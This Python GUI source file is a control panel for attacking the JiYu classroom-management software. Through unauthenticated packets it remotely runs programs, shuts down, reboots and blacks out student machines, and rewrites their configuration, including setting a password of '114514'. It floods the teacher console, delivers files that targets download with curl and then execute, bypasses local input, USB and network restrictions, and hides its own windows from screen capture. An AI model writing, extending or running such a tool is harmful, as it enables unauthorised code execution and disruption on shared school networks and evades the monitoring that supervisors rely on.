# -*- coding: utf-8 -*-
"""极域控制台（GUI）

左侧功能页，右侧原始输出与命令行。ESC 或关闭窗口最小化到托盘。
启动时自动开启“键鼠限制破解”和“广播窗口控制”，可在本地页关掉。

运行：python ui.py
"""

from __future__ import annotations

import ctypes
import queue
import socket
import sys
import threading
import tkinter as tk
from pathlib import Path
from tkinter import filedialog, ttk

import core.protocol as P
from actions import delivery, jyctl, sysctl, teacher
from core import netunlock, winlocal

COMD_PORT = 4988
TEACHER_PORT = teacher.DEFAULT_TEACHER_PORT

PRESET_LABELS = {
    "protect": "禁止关闭极域",
    "unprotect": "解除极域保护",
    "password": "改密码 114514",
    "offline_lock": "离线自动锁屏",
}


def app_dir() -> Path:
    """程序所在目录（打包后是 exe 目录，源码运行时是项目目录）。"""
    if getattr(sys, "frozen", False):
        return Path(sys.executable).resolve().parent
    return Path(__file__).resolve().parent


def resource_path(name: str) -> Path:
    base = getattr(sys, "_MEIPASS", None)
    return Path(base) / name if base else app_dir() / name


ICON_PATH = resource_path("assets/seal.ico")
HOST_FILE = app_dir() / "host.txt"


def read_host_file() -> list[str]:
    """读同目录 host.txt，一行一个地址，# 后为注释。"""
    try:
        text = HOST_FILE.read_text(encoding="utf-8", errors="ignore")
    except OSError:
        return []
    out: list[str] = []
    for line in text.splitlines():
        line = line.split("#", 1)[0].replace(",", " ").strip()
        out.extend(x for x in line.split() if x)
    return out


class _Writer:
    """把 stdout / stderr 接到日志队列。"""

    def __init__(self, q: queue.Queue):
        self._q = q

    def write(self, s: str) -> None:
        if s:
            self._q.put(s)

    def flush(self) -> None:
        pass


class App:
    def __init__(self, root: tk.Tk):
        self.root = root
        self._log_q: queue.Queue = queue.Queue()
        self._tray_q: queue.Queue = queue.Queue()
        self._tray: winlocal.TrayIcon | None = None
        self._closing = False

        self.hooks = winlocal.HookGuard()
        self.guard = winlocal.BroadcastGuard()

        sys.stdout = _Writer(self._log_q)
        sys.stderr = _Writer(self._log_q)

        root.title("极域控制台")
        root.geometry("980x640")
        root.minsize(920, 580)
        try:
            root.tk.call("tk", "scaling", root.winfo_fpixels("1i") / 72.0)
        except tk.TclError:
            pass
        if ICON_PATH.exists():
            try:
                root.iconbitmap(default=str(ICON_PATH))
            except tk.TclError:
                pass
        self._style()

        self._vars()
        self._build_top()
        self._build_body()
        self._build_status()

        root.bind("<Escape>", lambda _e: self.hide_to_tray())
        root.bind("<Unmap>", self._on_unmap)
        root.protocol("WM_DELETE_WINDOW", self.hide_to_tray)

        hosts = read_host_file()
        if hosts:
            print(f"[host.txt] 载入 {len(hosts)} 个目标")
        root.after(80, self._drain_log)
        root.after(100, self._poll_tray)
        root.after(200, self._apply_local)

        print("[启动] 极域控制台就绪")
        if not winlocal.is_admin():
            print("[提示] 当前不是管理员，TDKeybd 解锁与钩子可能无效")

    # ------------------------------------------------------------------
    # 基础
    # ------------------------------------------------------------------

    def _style(self) -> None:
        style = ttk.Style()
        try:
            style.theme_use("clam")
        except tk.TclError:
            pass
        style.configure(".", font=("Microsoft YaHei UI", 9))
        style.configure("TLabelframe.Label", font=("Microsoft YaHei UI", 9, "bold"))
        style.configure("Hint.TLabel", foreground="#666666")
        style.configure("Status.TLabel", foreground="#444444")
        style.configure("Go.TButton", padding=(8, 2))

    def _vars(self) -> None:
        self.v_targets = tk.StringVar()
        self.v_port = tk.StringVar(value=str(COMD_PORT))

        self.v_run_path = tk.StringVar(value="notepad.exe")
        self.v_run_args = tk.StringVar()
        self.v_run_show = tk.StringVar(value="0")
        self.v_run_force = tk.BooleanVar(value=False)

        self.v_open = tk.StringVar()
        self.v_msg = tk.StringVar(value="你好")
        self.v_msg_min = tk.StringVar(value="1")

        self.v_delay = tk.StringVar(value="0")
        self.v_power_text = tk.StringVar()
        self.v_power_force = tk.BooleanVar(value=True)

        self.v_black_timeout = tk.StringVar(value="10")
        self.v_black_lock = tk.BooleanVar(value=True)
        self.v_black_text = tk.StringVar()
        self.v_black_local = tk.BooleanVar(value=False)

        self.v_preset = tk.StringVar(value="protect")
        self.v_cfg_password = tk.StringVar()
        self.v_limit_a = tk.StringVar(value="80")
        self.v_limit_b = tk.StringVar(value="80")
        self.v_limit_enable = tk.BooleanVar(value=False)
        self.v_offline_duration = tk.StringVar(value="10")
        self.v_allow_net = tk.BooleanVar(value=False)
        self.v_prevent_kill = tk.StringVar(value="保持")
        self.v_lock_screen = tk.StringVar(value="保持")
        self.v_change_name = tk.StringVar(value="保持")
        self.v_disc_channel = tk.StringVar(value="32")

        self.v_len = tk.StringVar(value="512")
        self.v_len_count = tk.StringVar(value="1")
        self.v_files = tk.StringVar(value="200")
        self.v_name_len = tk.StringVar(value="0")
        self.v_chat = tk.StringVar(value="测试消息")
        self.v_chat_count = tk.StringVar(value="200")
        self.v_chat_threads = tk.StringVar(value="4")
        self.v_student_msg = tk.StringVar(value="测试消息")
        self.v_student_msg_count = tk.StringVar(value="1")

        self.v_file = tk.StringVar()
        self.v_dest = tk.StringVar()
        self.v_run_after = tk.BooleanVar(value=False)

        self.v_hook = tk.BooleanVar(value=True)
        self.v_guard = tk.BooleanVar(value=True)
        self.v_cmd = tk.StringVar()

    def _build_top(self) -> None:
        top = ttk.Frame(self.root, padding=(10, 8, 10, 4))
        top.grid(row=0, column=0, sticky="ew")
        ttk.Label(top, text="目标 IP").pack(side="left")
        ttk.Entry(top, textvariable=self.v_targets, width=34).pack(
            side="left", padx=(6, 12))
        ttk.Label(top, text="COMD 端口").pack(side="left")
        ttk.Spinbox(top, from_=1, to=65535, width=7,
                    textvariable=self.v_port).pack(side="left", padx=(6, 12))
        ttk.Label(top, text="多个目标用逗号或空格分隔",
                  style="Hint.TLabel").pack(side="left")

    def _build_body(self) -> None:
        body = ttk.Frame(self.root, padding=(10, 0, 10, 6))
        body.grid(row=1, column=0, sticky="nsew")
        body.columnconfigure(0, weight=1)
        body.columnconfigure(1, weight=0)
        body.rowconfigure(0, weight=1)
        self.root.rowconfigure(1, weight=1)
        self.root.columnconfigure(0, weight=1)

        self.nb = ttk.Notebook(body)
        self.nb.grid(row=0, column=0, sticky="nsew", padx=(0, 8))

        self._tab_student()
        self._tab_teacher()
        self._tab_delivery()
        self._tab_local()
        self._panel_log(body)

    def _tab(self, title: str) -> ttk.Frame:
        f = ttk.Frame(self.nb, padding=(10, 8))
        self.nb.add(f, text=title)
        return f

    def _panel_log(self, parent) -> None:
        box = ttk.LabelFrame(parent, text="输出 / 命令行", padding=(6, 4))
        box.grid(row=0, column=1, sticky="nsew")
        box.rowconfigure(0, weight=1)
        box.columnconfigure(0, weight=1)

        self.log_text = tk.Text(
            box, width=36, wrap="none", state="disabled",
            font=("Consolas", 9), bg="#1e1e1e", fg="#d4d4d4",
            insertbackground="#d4d4d4", relief="flat", padx=6, pady=4)
        self.log_text.grid(row=0, column=0, sticky="nsew")
        sb = ttk.Scrollbar(box, command=self.log_text.yview)
        sb.grid(row=0, column=1, sticky="ns")
        self.log_text.configure(yscrollcommand=sb.set)

        cmd = ttk.Frame(box)
        cmd.grid(row=1, column=0, columnspan=2, sticky="ew", pady=(4, 0))
        cmd.columnconfigure(0, weight=1)
        entry = ttk.Entry(cmd, textvariable=self.v_cmd)
        entry.grid(row=0, column=0, sticky="ew")
        entry.bind("<Return>", lambda _e: self._run_cli())
        ttk.Button(cmd, text="执行", width=6,
                   command=self._run_cli).grid(row=0, column=1, padx=(4, 0))
        ttk.Button(cmd, text="清空", width=6,
                   command=self._clear_log).grid(row=0, column=2, padx=(4, 0))

    def _build_status(self) -> None:
        bar = ttk.Frame(self.root, padding=(10, 0, 10, 6))
        bar.grid(row=2, column=0, sticky="ew")
        self.status = tk.StringVar(value="就绪")
        ttk.Label(bar, textvariable=self.status,
                  style="Status.TLabel").pack(side="left")
        ttk.Button(bar, text="最小化到托盘", command=self.hide_to_tray).pack(
            side="right")

    # ------------------------------------------------------------------
    # 学生端
    # ------------------------------------------------------------------

    def _tab_student(self) -> None:
        f = self._tab("学生端")
        f.columnconfigure(1, weight=1)

        r = 0
        ttk.Label(f, text="运行").grid(row=r, column=0, sticky="w", pady=3)
        row = ttk.Frame(f)
        row.grid(row=r, column=1, columnspan=3, sticky="ew")
        ttk.Entry(row, textvariable=self.v_run_path, width=22).pack(
            side="left", fill="x", expand=True)
        ttk.Label(row, text="参数").pack(side="left", padx=(8, 4))
        ttk.Entry(row, textvariable=self.v_run_args, width=10).pack(side="left")
        ttk.Label(row, text="显示").pack(side="left", padx=(8, 4))
        ttk.Combobox(row, textvariable=self.v_run_show, width=3,
                     state="readonly", values=("0", "1", "2")).pack(side="left")
        ttk.Checkbutton(row, text="强制", variable=self.v_run_force).pack(
            side="left", padx=6)
        ttk.Button(row, text="执行", style="Go.TButton",
                   command=self.act_run).pack(side="left")

        r += 1
        ttk.Label(f, text="打开").grid(row=r, column=0, sticky="w", pady=3)
        row = ttk.Frame(f)
        row.grid(row=r, column=1, columnspan=3, sticky="ew")
        ttk.Entry(row, textvariable=self.v_open).pack(
            side="left", fill="x", expand=True)
        ttk.Button(row, text="打开", style="Go.TButton", width=7,
                   command=self.act_open).pack(side="left", padx=(6, 0))

        r += 1
        ttk.Label(f, text="气泡").grid(row=r, column=0, sticky="w", pady=3)
        row = ttk.Frame(f)
        row.grid(row=r, column=1, columnspan=3, sticky="ew")
        ttk.Entry(row, textvariable=self.v_msg).pack(
            side="left", fill="x", expand=True)
        ttk.Label(row, text="分钟").pack(side="left", padx=(8, 4))
        ttk.Spinbox(row, from_=0, to=60, width=4,
                    textvariable=self.v_msg_min).pack(side="left")
        ttk.Button(row, text="发送", style="Go.TButton", width=7,
                   command=self.act_msg).pack(side="left", padx=(6, 0))

        r += 1
        ttk.Label(f, text="电源").grid(row=r, column=0, sticky="w", pady=3)
        row = ttk.Frame(f)
        row.grid(row=r, column=1, columnspan=3, sticky="ew")
        ttk.Label(row, text="延迟").pack(side="left")
        ttk.Spinbox(row, from_=0, to=600, width=5,
                    textvariable=self.v_delay).pack(side="left", padx=(4, 8))
        ttk.Label(row, text="提示").pack(side="left")
        ttk.Entry(row, textvariable=self.v_power_text, width=10).pack(
            side="left", padx=(4, 8))
        ttk.Checkbutton(row, text="强制", variable=self.v_power_force).pack(
            side="left")
        ttk.Button(row, text="关机", width=5,
                   command=self.act_shutdown).pack(side="left", padx=4)
        ttk.Button(row, text="重启", width=5,
                   command=self.act_reboot).pack(side="left")
        ttk.Button(row, text="退出", width=5,
                   command=self.act_exit).pack(side="left", padx=(4, 0))

        r += 1
        ttk.Label(f, text="黑屏").grid(row=r, column=0, sticky="w", pady=3)
        row = ttk.Frame(f)
        row.grid(row=r, column=1, columnspan=3, sticky="ew")
        ttk.Label(row, text="秒").pack(side="left")
        ttk.Spinbox(row, from_=1, to=600, width=5,
                    textvariable=self.v_black_timeout).pack(side="left", padx=(4, 8))
        ttk.Checkbutton(row, text="锁定键鼠",
                        variable=self.v_black_lock).pack(side="left")
        ttk.Checkbutton(row, text="本地计时", variable=self.v_black_local).pack(
            side="left", padx=6)
        ttk.Entry(row, textvariable=self.v_black_text, width=12).pack(
            side="left", padx=(4, 6))
        ttk.Button(row, text="黑屏", style="Go.TButton", width=7,
                   command=self.act_black).pack(side="left")

        r += 1
        ttk.Label(f, text="聊天").grid(row=r, column=0, sticky="w", pady=3)
        row = ttk.Frame(f)
        row.grid(row=r, column=1, columnspan=3, sticky="ew")
        ttk.Entry(row, textvariable=self.v_student_msg).pack(
            side="left", fill="x", expand=True)
        ttk.Label(row, text="条数").pack(side="left", padx=(8, 4))
        ttk.Spinbox(row, from_=1, to=2000, width=6,
                    textvariable=self.v_student_msg_count).pack(
            side="left", padx=(0, 6))
        ttk.Button(row, text="发送", width=7,
                   command=self.act_student_chat).pack(side="left")

        r += 1
        cfg = ttk.LabelFrame(f, text="写配置（0x4000/0x06）", padding=(8, 6))
        cfg.grid(row=r, column=0, columnspan=4, sticky="ew", pady=(8, 4))

        line = ttk.Frame(cfg)
        line.grid(row=0, column=0, sticky="ew", pady=(0, 4))
        ttk.Label(line, text="预设").pack(side="left")
        cb = ttk.Combobox(line, state="readonly", width=16,
                          values=[PRESET_LABELS[k] for k in PRESET_LABELS])
        cb.set(PRESET_LABELS[self.v_preset.get()])
        cb.pack(side="left", padx=(4, 6))

        def _pick(_e=None):
            name = next(k for k, v in PRESET_LABELS.items() if v == cb.get())
            self.v_preset.set(name)

        cb.bind("<<ComboboxSelected>>", _pick)
        ttk.Button(line, text="应用预设", width=9,
                   command=self.act_config).pack(side="left")

        line = ttk.Frame(cfg)
        line.grid(row=1, column=0, sticky="ew", pady=2)
        ttk.Label(line, text="密码").pack(side="left")
        ttk.Entry(line, textvariable=self.v_cfg_password, width=14).pack(
            side="left", padx=(4, 10))
        ttk.Label(line, text="限速").pack(side="left")
        ttk.Spinbox(line, from_=1, to=100, width=4,
                    textvariable=self.v_limit_a).pack(side="left", padx=(4, 2))
        ttk.Label(line, text="/").pack(side="left")
        ttk.Spinbox(line, from_=1, to=100, width=4,
                    textvariable=self.v_limit_b).pack(side="left", padx=(2, 8))
        ttk.Checkbutton(line, text="启用限速",
                        variable=self.v_limit_enable).pack(side="left")

        line = ttk.Frame(cfg)
        line.grid(row=2, column=0, sticky="ew", pady=2)
        ttk.Label(line, text="离线时长").pack(side="left")
        ttk.Spinbox(line, from_=0, to=600, width=5,
                    textvariable=self.v_offline_duration).pack(
            side="left", padx=(4, 8))
        ttk.Checkbutton(line, text="允许联网",
                        variable=self.v_allow_net).pack(side="left", padx=(0, 12))
        ttk.Label(line, text="防杀").pack(side="left")
        ttk.Combobox(line, textvariable=self.v_prevent_kill, width=4,
                     state="readonly",
                     values=("保持", "开启", "关闭")).pack(side="left", padx=(4, 8))
        ttk.Label(line, text="锁屏").pack(side="left")
        ttk.Combobox(line, textvariable=self.v_lock_screen, width=4,
                     state="readonly",
                     values=("保持", "开启", "关闭")).pack(side="left", padx=(4, 8))
        ttk.Label(line, text="改名").pack(side="left")
        ttk.Combobox(line, textvariable=self.v_change_name, width=4,
                     state="readonly",
                     values=("保持", "开启", "关闭")).pack(side="left", padx=(4, 0))

        line = ttk.Frame(cfg)
        line.grid(row=3, column=0, sticky="ew", pady=(6, 0))
        ttk.Button(line, text="应用自定义", width=10,
                   command=self.act_config_custom).pack(side="left")
        ttk.Label(line, text="断开到频道").pack(side="left", padx=(12, 4))
        ttk.Spinbox(line, from_=1, to=32, width=4,
                    textvariable=self.v_disc_channel).pack(side="left", padx=(0, 4))
        ttk.Button(line, text="断开极域", width=9,
                   command=self.act_disconnect).pack(side="left")
        ttk.Label(line, style="Hint.TLabel",
                  text="实质是写 ChannelId").pack(side="left", padx=(6, 0))

        r += 1
        ttk.Label(f, style="Hint.TLabel",
                  text="COMD 单播，无需先登记教师；所有操作只发给上面的目标。").grid(
            row=r, column=0, columnspan=4, sticky="w", pady=(6, 0))

    # ------------------------------------------------------------------
    # 教师端
    # ------------------------------------------------------------------

    def _tab_teacher(self) -> None:
        f = self._tab("教师端")
        f.columnconfigure(1, weight=1)

        r = 0
        self.lbl_channel = ttk.Label(f, text="频道：读取中…")
        self.lbl_channel.grid(row=r, column=0, columnspan=2, sticky="w")
        ttk.Button(f, text="重新读取", command=self.refresh_channel).grid(
            row=r, column=2, sticky="e")

        r += 1
        ttk.Label(f, text="超长路径").grid(row=r, column=0, sticky="w", pady=4)
        row = ttk.Frame(f)
        row.grid(row=r, column=1, columnspan=2, sticky="ew")
        ttk.Label(row, text="字符").pack(side="left")
        ttk.Spinbox(row, from_=1, to=4096, width=6,
                    textvariable=self.v_len).pack(side="left", padx=(4, 8))
        ttk.Label(row, text="次数").pack(side="left")
        ttk.Spinbox(row, from_=1, to=500, width=5,
                    textvariable=self.v_len_count).pack(side="left", padx=(4, 8))
        ttk.Button(row, text="发送", style="Go.TButton", width=7,
                   command=self.act_maxpath).pack(side="left")

        r += 1
        ttk.Label(f, text="批量提交").grid(row=r, column=0, sticky="w", pady=4)
        row = ttk.Frame(f)
        row.grid(row=r, column=1, columnspan=2, sticky="ew")
        ttk.Label(row, text="条数").pack(side="left")
        ttk.Spinbox(row, from_=1, to=5000, width=7,
                    textvariable=self.v_files).pack(side="left", padx=(4, 8))
        ttk.Label(row, text="文件名长度").pack(side="left")
        ttk.Spinbox(row, from_=0, to=1200, width=6,
                    textvariable=self.v_name_len).pack(side="left", padx=(4, 8))
        ttk.Button(row, text="发送", style="Go.TButton", width=7,
                   command=self.act_flood).pack(side="left")

        r += 1
        ttk.Label(f, text="聊天轰炸").grid(row=r, column=0, sticky="w", pady=4)
        row = ttk.Frame(f)
        row.grid(row=r, column=1, columnspan=2, sticky="ew")
        ttk.Entry(row, textvariable=self.v_chat).pack(
            side="left", fill="x", expand=True)
        ttk.Label(row, text="条数").pack(side="left", padx=(8, 4))
        ttk.Spinbox(row, from_=1, to=20000, width=7,
                    textvariable=self.v_chat_count).pack(side="left")
        ttk.Label(row, text="线程").pack(side="left", padx=(8, 4))
        ttk.Spinbox(row, from_=1, to=32, width=4,
                    textvariable=self.v_chat_threads).pack(side="left", padx=(0, 6))
        ttk.Button(row, text="轰炸", style="Go.TButton", width=7,
                   command=self.act_chat).pack(side="left")

        r += 1
        ttk.Label(f, style="Hint.TLabel",
                  text="超长路径/批量提交走 TCP 4806；聊天按频道端口 5000+频道*512。").grid(
            row=r, column=0, columnspan=3, sticky="w", pady=(10, 0))

        self.refresh_channel()

    # ------------------------------------------------------------------
    # 投递 / 本地
    # ------------------------------------------------------------------

    def _tab_delivery(self) -> None:
        f = self._tab("投递")
        f.columnconfigure(1, weight=1)

        ttk.Label(f, text="文件").grid(row=0, column=0, sticky="w", pady=4)
        row = ttk.Frame(f)
        row.grid(row=0, column=1, sticky="ew")
        ttk.Entry(row, textvariable=self.v_file).pack(
            side="left", fill="x", expand=True)
        ttk.Button(row, text="浏览", width=6,
                   command=self._pick_file).pack(side="left", padx=(6, 0))

        ttk.Label(f, text="目标目录").grid(row=1, column=0, sticky="w", pady=4)
        ttk.Entry(f, textvariable=self.v_dest).grid(row=1, column=1, sticky="ew")
        ttk.Label(f, style="Hint.TLabel",
                  text="留空写到 C:\\Users\\Public").grid(
            row=2, column=1, sticky="w")

        ttk.Checkbutton(f, text="下载完成后执行",
                        variable=self.v_run_after).grid(
            row=3, column=1, sticky="w", pady=6)
        ttk.Button(f, text="投递", style="Go.TButton",
                   command=self.act_deliver).grid(row=4, column=1, sticky="w")

        ttk.Label(f, style="Hint.TLabel",
                  text="自动起临时 HTTP 服务，下发 curl 下载，传输完成后再执行。").grid(
            row=5, column=0, columnspan=2, sticky="w", pady=(12, 0))

    def _tab_local(self) -> None:
        f = self._tab("本地")
        ttk.Checkbutton(f, text="破解键盘 / 鼠标限制（循环低级钩子 + TDKeybd 解锁）",
                        variable=self.v_hook,
                        command=self._apply_local).grid(row=0, column=0,
                                                        sticky="w", pady=4)
        ttk.Checkbutton(f, text="长按 3 秒 Esc 最小化 / 恢复“屏幕广播”窗口（并关闭黑屏窗口）",
                        variable=self.v_guard,
                        command=self._apply_local).grid(row=1, column=0,
                                                        sticky="w", pady=4)
        ttk.Label(f, style="Hint.TLabel",
                  text="启动后自动开启，取消勾选即可关闭。做法与旧版一致。").grid(
            row=2, column=0, sticky="w", pady=(6, 10))

        box = ttk.LabelFrame(f, text="限制解除（本机）", padding=(8, 6))
        box.grid(row=3, column=0, sticky="ew")
        ttk.Button(box, text="U 盘解禁", width=10,
                   command=self.act_usb_unlock).grid(row=0, column=0, padx=(0, 6))
        ttk.Button(box, text="解除 HTTP 拦截", width=14,
                   command=self.act_lsp_unlock).grid(row=0, column=1, padx=(0, 6))
        ttk.Button(box, text="停止网络过滤", width=12,
                   command=self.act_netfilter_stop).grid(row=0, column=2,
                                                         padx=(0, 6))
        ttk.Button(box, text="恢复正常", width=9,
                   command=self.act_netfilter_restore).grid(row=0, column=3)
        self.lbl_netfilter = ttk.Label(box, style="Hint.TLabel", text="")
        self.lbl_netfilter.grid(row=1, column=0, columnspan=4,
                                sticky="w", pady=(6, 0))
        self.refresh_netfilter()

    # ------------------------------------------------------------------
    # 通用动作
    # ------------------------------------------------------------------

    def _ips(self) -> list[str]:
        raw = self.v_targets.get().replace(",", " ").replace(";", " ")
        ips = [x for x in raw.split() if x]
        for ip in read_host_file():
            if ip not in ips:
                ips.append(ip)
        if not ips:
            raise ValueError("请先填写目标 IP，或在程序目录放 host.txt")
        return ips

    def _port(self) -> int:
        return int(self.v_port.get())

    def _bg(self, fn) -> None:
        def job():
            try:
                fn()
            except Exception as exc:  # noqa: BLE001
                print(f"[错误] {exc}")

        threading.Thread(target=job, daemon=True).start()

    def _send(self, pkt: bytes, desc: str) -> None:
        try:
            P.check(pkt)
            ips, port = self._ips(), self._port()
        except Exception as exc:  # noqa: BLE001
            print(f"[错误] {exc}")
            return

        def job():
            with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
                for ip in ips:
                    s.sendto(pkt, (ip, port))
                    print(f"[发送] {ip}:{port}  {desc}  ({len(pkt)}B)")

        self._bg(job)

    def _clear_log(self) -> None:
        self.log_text.configure(state="normal")
        self.log_text.delete("1.0", "end")
        self.log_text.configure(state="disabled")

    def _drain_log(self) -> None:
        chunks = []
        while True:
            try:
                chunks.append(self._log_q.get_nowait())
            except queue.Empty:
                break
        if chunks:
            self.log_text.configure(state="normal")
            self.log_text.insert("end", "".join(chunks))
            self.log_text.see("end")
            self.log_text.configure(state="disabled")
        self.root.after(80, self._drain_log)

    def _pick_file(self) -> None:
        path = filedialog.askopenfilename()
        if path:
            self.v_file.set(path)

    # ------------------------------------------------------------------
    # 学生端动作
    # ------------------------------------------------------------------

    def act_run(self) -> None:
        path, args = self.v_run_path.get().strip(), self.v_run_args.get()
        pkt = P.p_run(path, args, show=int(self.v_run_show.get()),
                      force=self.v_run_force.get())
        self._send(pkt, f"run {path} {args}".strip())

    def act_open(self) -> None:
        target = self.v_open.get().strip()
        if not target:
            print("[错误] 打开目标为空")
            return
        self._send(P.p_open(target), f"open {target}")

    def act_msg(self) -> None:
        text = self.v_msg.get()
        self._send(sysctl.message(text, int(self.v_msg_min.get())),
                   f"msg {text!r}")

    def act_shutdown(self) -> None:
        self._send(sysctl.shutdown(int(self.v_delay.get()),
                                   self.v_power_force.get(),
                                   self.v_power_text.get() or None),
                   "shutdown")

    def act_reboot(self) -> None:
        self._send(sysctl.reboot(int(self.v_delay.get()),
                                 self.v_power_force.get(),
                                 self.v_power_text.get() or None),
                   "reboot")

    def act_exit(self) -> None:
        self._send(sysctl.exit_student(), "exit student")

    def act_black(self) -> None:
        self._send(sysctl.blackscreen(
            lock_input=self.v_black_lock.get(),
            timeout=int(self.v_black_timeout.get()),
            text=self.v_black_text.get() or None,
            local_timer=self.v_black_local.get()), "blackscreen")

    def act_config(self) -> None:
        self._send(jyctl.preset(self.v_preset.get()),
                   f"config {self.v_preset.get()}")

    def act_config_custom(self) -> None:
        tri = {"保持": jyctl.KEEP, "开启": jyctl.ON, "关闭": jyctl.OFF}
        offline = int(self.v_offline_duration.get())
        pkt = jyctl.config(
            offline_enable=1 if offline > 0 else 0,
            offline_duration=offline,
            limits_enable=1 if self.v_limit_enable.get() else 0,
            allow_net=1 if self.v_allow_net.get() else 0,
            limit_a=int(self.v_limit_a.get()),
            limit_b=int(self.v_limit_b.get()),
            password=self.v_cfg_password.get().strip() or None,
            prevent_kill=tri[self.v_prevent_kill.get()],
            lock_screen=tri[self.v_lock_screen.get()],
            change_name=tri[self.v_change_name.get()],
        )
        self._send(pkt, "config custom")

    def act_disconnect(self) -> None:
        ch = int(self.v_disc_channel.get())
        self._send(jyctl.disconnect(channel=ch), f"disconnect → channel {ch}")

    # ------------------------------------------------------------------
    # 教师端动作
    # ------------------------------------------------------------------

    def refresh_channel(self) -> None:
        ch, src = teacher.channel_source()
        if ch is None:
            self.channel = 1
            self.lbl_channel.configure(text=f"频道：未读到（{src}），按 1 计算")
        else:
            self.channel = ch
            self.lbl_channel.configure(
                text=f"频道：{ch}（{src}）→ 会话端口 {teacher.session_port(ch)}")

    def act_maxpath(self) -> None:
        ips = self._ips()
        length, count = int(self.v_len.get()), int(self.v_len_count.get())

        def job():
            for ip in ips:
                n = teacher.maxpath(ip, length, count=count, port=TEACHER_PORT)
                print(f"[教师] {ip} 超长路径 {length} 字符 × {count}，共 {n}B")

        self._bg(job)

    def act_flood(self) -> None:
        ips = self._ips()
        files, name_len = int(self.v_files.get()), int(self.v_name_len.get())

        def job():
            for ip in ips:
                n = teacher.submit_flood(ip, files, name_len=name_len,
                                         port=TEACHER_PORT)
                print(f"[教师] {ip} 批量提交 {n} 条")

        self._bg(job)

    def act_chat(self) -> None:
        ips = self._ips()
        text = self.v_chat.get()
        count = int(self.v_chat_count.get())
        threads = int(self.v_chat_threads.get())
        port = teacher.session_port(self.channel)

        def job():
            for ip in ips:
                teacher.chat_flood(ip, text, port=port, count=count,
                                   threads=threads)
                print(f"[教师] {ip} 聊天轰炸 {count} 条 → {port}")

        self._bg(job)

    def act_student_chat(self) -> None:
        ips = self._ips()
        text = self.v_student_msg.get()
        count = int(self.v_student_msg_count.get())

        def job():
            for ip in ips:
                n = teacher.student_chat(ip, text, count=count)
                print(f"[学生] {ip} 聊天消息 {n} 条 → {teacher.DEFAULT_STUDENT_PORT}")

        self._bg(job)

    # ------------------------------------------------------------------
    # 投递
    # ------------------------------------------------------------------

    def act_deliver(self) -> None:
        file = self.v_file.get().strip()
        if not file:
            print("[错误] 请先选择文件")
            return
        ips = self._ips()
        dest = self.v_dest.get().strip() or None
        run_after = self.v_run_after.get()
        port = self._port()

        def job():
            res = delivery.deliver(file, ips, dest=dest, run_after=run_after,
                                   comd_port=port)
            for ip, info in res["targets"].items():
                print(f"[投递] {ip} 下发={info['sent']} "
                      f"下载={info['downloaded']} 执行={info['executed']}")

        self._bg(job)

    # ------------------------------------------------------------------
    # 本地
    # ------------------------------------------------------------------

    def _apply_local(self) -> None:
        want_hook, want_guard = self.v_hook.get(), self.v_guard.get()
        if want_hook and not self.hooks.running:
            self.hooks.start()
        elif not want_hook and self.hooks.running:
            self.hooks.stop()
        if want_guard and not self.guard.running:
            self.guard.start()
        elif not want_guard and self.guard.running:
            self.guard.stop()

    def _report(self, res: tuple[bool, str]) -> None:
        ok, msg = res
        print(("[本地] " if ok else "[失败] ") + msg)
        self.root.after(0, self.refresh_netfilter)

    def act_usb_unlock(self) -> None:
        self._bg(lambda: self._report(netunlock.usb_unlock()))

    def act_lsp_unlock(self) -> None:
        self._bg(lambda: self._report(netunlock.lsp_unlock()))

    def act_netfilter_stop(self) -> None:
        self._bg(lambda: self._report(netunlock.netfilter_stop()))

    def act_netfilter_restore(self) -> None:
        self._bg(lambda: self._report(netunlock.netfilter_restore()))

    def refresh_netfilter(self) -> None:
        try:
            self.lbl_netfilter.configure(text=netunlock.netfilter_status())
        except Exception:  # noqa: BLE001
            pass

    # ------------------------------------------------------------------
    # 托盘 / 退出
    # ------------------------------------------------------------------

    def hide_to_tray(self) -> None:
        if self._closing:
            return
        if self._tray is None:
            self._tray = winlocal.TrayIcon(
                "极域控制台",
                on_show=lambda: self._tray_q.put("show"),
                on_exit=lambda: self._tray_q.put("exit"),
                icon_path=str(ICON_PATH) if ICON_PATH.exists() else None)
            self._tray.start()
        self.root.withdraw()
        self.status.set("已最小化到托盘，左键图标恢复")

    def _on_unmap(self, event) -> None:
        """点右上角最小化时也收进托盘，而不是留在任务栏。"""
        if event.widget is not self.root or self._closing:
            return
        try:
            if self.root.state() == "iconic":
                self.root.after(0, self.hide_to_tray)
        except tk.TclError:
            pass

    def _poll_tray(self) -> None:
        try:
            while True:
                ev = self._tray_q.get_nowait()
                if ev == "show":
                    self.root.deiconify()
                    self.root.state("normal")
                    self.root.lift()
                    self.root.focus_force()
                    self.status.set("就绪")
                elif ev == "exit":
                    self.quit_app()
                    return
        except queue.Empty:
            pass
        self.root.after(100, self._poll_tray)

    def quit_app(self) -> None:
        self._closing = True
        self.hooks.stop()
        self.guard.stop()
        if self._tray:
            self._tray.stop()
            self._tray = None
        self.root.quit()
        self.root.destroy()

    # ------------------------------------------------------------------
    # 右侧命令行
    # ------------------------------------------------------------------

    def _run_cli(self) -> None:
        line = self.v_cmd.get().strip()
        if not line:
            return
        self.v_cmd.set("")
        print(f"\n>>> {line}")

        def job():
            import shlex
            try:
                from cli import main as cli_main
                cli_main(shlex.split(line, posix=False))
            except SystemExit:
                pass
            except Exception as exc:  # noqa: BLE001
                print(f"[错误] {exc}")

        self._bg(job)


def _enable_anticapture(root) -> None:
    """2 级反截屏：本进程所有窗口在截屏/录屏中完全不可见。"""
    user32 = ctypes.windll.user32
    kernel32 = ctypes.windll.kernel32
    my_pid = kernel32.GetCurrentProcessId()

    @ctypes.WINFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p)
    def _cb(hwnd, _lp):
        pid = ctypes.c_ulong()
        user32.GetWindowThreadProcessId(hwnd, ctypes.byref(pid))
        if pid.value == my_pid:
            try:
                user32.SetWindowDisplayAffinity(hwnd, 0x00000011)
            except Exception:
                pass
        return True

    def _apply():
        try:
            user32.EnumWindows(_cb, 0)
        except Exception:
            pass
        root.after(2000, _apply)

    _apply()


def main() -> None:
    if not winlocal.is_admin():
        if winlocal.elevate():
            return
        ctypes.windll.user32.MessageBoxW(
            None, "需要管理员权限才能运行极域控制台。", "极域控制台", 0x10)
        return
    winlocal.enable_dpi_awareness()
    root = tk.Tk()
    App(root)
    _enable_anticapture(root)
    root.mainloop()


if __name__ == "__main__":
    main()
